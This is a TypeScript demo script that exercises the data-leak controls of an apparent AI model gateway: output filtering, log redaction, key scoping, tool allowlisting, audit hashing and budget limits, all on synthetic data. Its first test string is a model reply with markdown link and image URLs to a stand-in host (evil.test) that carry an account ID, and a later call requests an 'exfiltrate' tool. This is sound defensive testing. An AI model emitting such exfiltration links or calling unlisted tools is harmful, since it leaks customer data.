// End-to-end demo of each leak path and its control. No network, synthetic data only.
import { filterOutput } from "../../src/output-filter.ts";
import { redact } from "../../src/redact.ts";
import { KeyRegistry } from "../../src/keys.ts";
import { ModelGateway, refMatches } from "../../src/gateway.ts";

const policy = { allowHosts: ["assets.valmora.lab"] };

console.log("== 1. output exfiltration (link + image) ==");
const leak = "Here is your statement: [view](https://evil.test/x?acc-1001) and ![logo](https://pics.evil.test/acc-1001.png)";
const f = filterOutput(leak, policy);
console.log("  blocked:", f.blocked.length, "->", f.blocked.join(" | "));
console.log("  safe:", f.safe);
const okImg = filterOutput("![logo](https://assets.valmora.lab/logo.png)", policy);
console.log("  allowed image passes:", okImg.blocked.length === 0);

console.log("== 2. log redaction ==");
const line = "ticket from jane@valmora.lab: move acc-1001 to ****9999, call +1 202 555 0143";
console.log("  before:", line);
console.log("  after :", redact(line, ["Jane Doe"]));

console.log("== 3. scoped key / leaked key ==");
const kr = new KeyRegistry();
kr.issue("leaked-broad", ["read_accounts", "propose_refund", "propose_payee_change"], 1000000);
console.log("  broad key can move payees:", kr.authorize("leaked-broad", "propose_payee_change", 0).ok, "(dangerous)");
kr.rotate("leaked-broad", "scoped-read");
const scoped = kr.issue("scoped-read2", ["read_accounts"], 500);
console.log("  after rotate, old key dead:", !kr.authorize("leaked-broad", "read_accounts", 0).ok);
console.log("  scoped key limited to read:", !kr.authorize("scoped-read2", "propose_payee_change", 0).ok);

console.log("== 4. model gateway: log + per-tool + audit ==");
const gw = new ModelGateway("audit-secret", { dailyLimitMinor: 600, maxCallsPerMin: 100 }, "api.model.valmora.lab");
const r1 = gw.call({ company: "valmora", user: "u1", tool: "answer_ticket", modelHost: "api.model.valmora.lab", tokens: 1200, costMinor: 20, rawIn: "customer acc-1001 asks for refund", rawOut: "proposal queued", allowedTools: ["answer_ticket"] });
console.log("  normal call:", r1.ok ? "ok" : r1.error);
const bad = gw.call({ company: "valmora", user: "u1", tool: "exfiltrate", modelHost: "api.model.valmora.lab", tokens: 10, costMinor: 1, allowedTools: ["answer_ticket"] });
console.log("  off-list tool:", bad.ok ? "ACCEPTED (bad)" : `denied — ${bad.error}`);
const row = gw.rows()[0];
console.log("  audit dataIn kind:", row.dataIn?.kind, "preview:", row.dataIn?.preview, "(no raw account)");
console.log("  re-hash proves it was acc-1001:", refMatches("audit-secret", row.dataIn!, "customer acc-1001 asks for refund"));

console.log("== 5. runaway loop hits budget ==");
const gw2 = new ModelGateway("s", { dailyLimitMinor: 100, maxCallsPerMin: 1000 }, "api.model.valmora.lab");
let stoppedAt = 0;
for (let i = 1; i <= 50; i++) {
  const r = gw2.call({ company: "valmora", user: "loop", tool: "answer_ticket", modelHost: "api.model.valmora.lab", tokens: 500, costMinor: 20, allowedTools: ["answer_ticket"] });
  if (!r.ok) { stoppedAt = i; break; }
}
console.log("  runaway stopped at call", stoppedAt, "spent", gw2.totalSpentMinor(), "(limit 100)");
console.log("  auditor replay:", gw2.replay("loop").length, "rows; last:", gw2.replay("loop").at(-1));
